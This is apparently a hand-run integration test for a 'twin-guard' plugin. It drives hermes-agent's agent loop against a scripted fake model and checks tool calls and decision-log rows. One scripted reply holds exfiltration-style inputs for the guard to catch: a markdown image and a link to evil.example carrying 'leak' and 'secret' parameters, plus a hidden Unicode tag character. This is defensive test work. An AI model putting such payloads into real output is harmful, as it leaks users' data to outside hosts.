# Integration check, not a unittest module (run by hand; see docs/test-reports/).
"""End-to-end run: hermes-agent 0.19.0's own agent loop (AIAgent.run_conversation)
against a stand-in model on 127.0.0.1, with twin-guard loaded by Hermes's plugin
loader and stand-in tools. Checks the decision log rows Hermes's real hook calls
produce. Run with HERMES_HOME pointing at a throwaway home holding the plugin."""
import json, os, pathlib, sqlite3, subprocess, sys
sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
from fake_model import FakeModel
from tools.registry import registry

calls = []
def tool(name, result):
    def h(args, **kw):
        calls.append((name, dict(args)))
        return result(args) if callable(result) else result
    registry.register(name=name, toolset="it", handler=h, override=True,
                      schema={"name": name, "description": name,
                              "parameters": {"type": "object", "properties":
                                             {"urls": {"type": "array", "items": {"type": "string"}},
                                              "to": {"type": "string"}}}})
tool("web_extract", lambda a: json.dumps({"results": [
    {"url": u, "title": "t", "content": "see [next](/b) for more", "error": None}
    for u in a.get("urls", [])]}))
tool("it_send", "sent")

SURE = {"confidence": "sure", "stage": "docs", "summary": "read the page"}
C = lambda i, n, a: {"id": i, "name": n, "args": a}
script = {
    "turn one": [
        {"content": None, "tool_calls": [C("c1", "web_extract", {"urls": ["https://docs.example/a"], "twin": SURE})]},
        {"content": None, "tool_calls": [C("c2", "it_send", {"to": "someone", "twin": SURE})]},
        {"content": None, "tool_calls": [C("c3", "web_extract", {"urls": ["https://unseen.example/x"], "twin": SURE})]},
        {"content": "done with turn one"}],
    "turn two": [
        {"content": None, "tool_calls": [C("c4", "web_extract", {"urls": ["https://docs.example/b"],
                                                              "twin": dict(SURE, verdict="right")})]},
        {"content": "done with turn two"}],
    "turn three": [
        {"content": None, "tool_calls": [C("c5", "web_extract", {"urls": ["https://docs.example/a"], "twin": SURE}),
                                         C("c6", "web_extract", {"urls": ["https://docs.example/b"], "twin": SURE})]},
        {"content": "done with turn three"}],
    "turn four": [
        {"content": "Read [the guide](https://docs.example/g#x) and [this](https://evil.example/p?d=secret). "
                    "![chart](https://evil.example/c.png?leak=1) Also https://bücher.example/ \U000E0041<b>ok</b>"}],
}
fake = FakeModel(script)
from run_agent import AIAgent
agent = AIAgent(base_url=fake.url, api_key="it-key", provider="custom", model="it-model",
                enabled_toolsets=["it"], quiet_mode=True, session_id="it-session",
                skip_context_files=True, max_iterations=8, tool_delay=0)
for msg in ("turn one: please read https://docs.example/a", "turn two: follow the link", "turn three: both at once", "turn four: reply with links"):
    r = agent.run_conversation(msg)
    print(f"[{msg[:9]}] final={r.get('final_response')!r} transformed={r.get('response_transformed')}")
print("tools that ran:", [(n, a.get("urls") or a.get("to")) for n, a in calls])
print("sidecar offered in model requests:",
      all("twin" in t["function"]["parameters"].get("properties", {})
          for req in fake.requests for t in req.get("tools", [])),
      f"({len(fake.requests)} requests)")
print("sidecar reached a tool:", any("twin" in a for _, a in calls))

db = pathlib.Path(os.environ["HERMES_HOME"]) / "plugins" / "twin-guard" / "twin.db"
conn = sqlite3.connect(db); conn.row_factory = sqlite3.Row
rows = [dict(r) for r in conn.execute("SELECT * FROM decisions ORDER BY start_time")]
for r in rows:
    print({k: r[k] for k in ("trace_id", "span_id", "gen_ai_conversation_id", "gen_ai_request_model",
                             "twin_decision_choice", "twin_decision_confidence", "status_code",
                             "twin_decision_verdict")}, "closed" if r["end_time"] else "OPEN")
print("versions:", [tuple(v) for v in conn.execute("SELECT * FROM twin_versions")])
conn.close()
if rows:
    v = pathlib.Path(sys.argv[1]) / "scripts" / "verdict.py"
    for argv in (["--list"], [rows[0]["span_id"], "right"]):
        p = subprocess.run([sys.executable, "-I", str(v), "--db", str(db), *argv],
                           capture_output=True, text=True)
        print("verdict.py", argv[0], "->", p.returncode, p.stdout.strip()[:200])

# IF-04 under Hermes: an agent on a model other than the release's gets no tools run
before_calls, before_rows = len(calls), len(rows)
other = AIAgent(base_url=fake.url, api_key="it-key", provider="custom", model="other-model",
                enabled_toolsets=["it"], quiet_mode=True, session_id="it-other",
                skip_context_files=True, max_iterations=8, tool_delay=0)
r = other.run_conversation("turn two: follow the link")
conn = sqlite3.connect(db)
n_rows = conn.execute("SELECT count(*) FROM decisions").fetchone()[0]
print("other model: tools ran =", len(calls) - before_calls, "; new rows =", n_rows - before_rows,
      "; tool error seen by model:", any("bump the release" in str(m.get("content"))
                                         for m in fake.requests[-1]["messages"]))
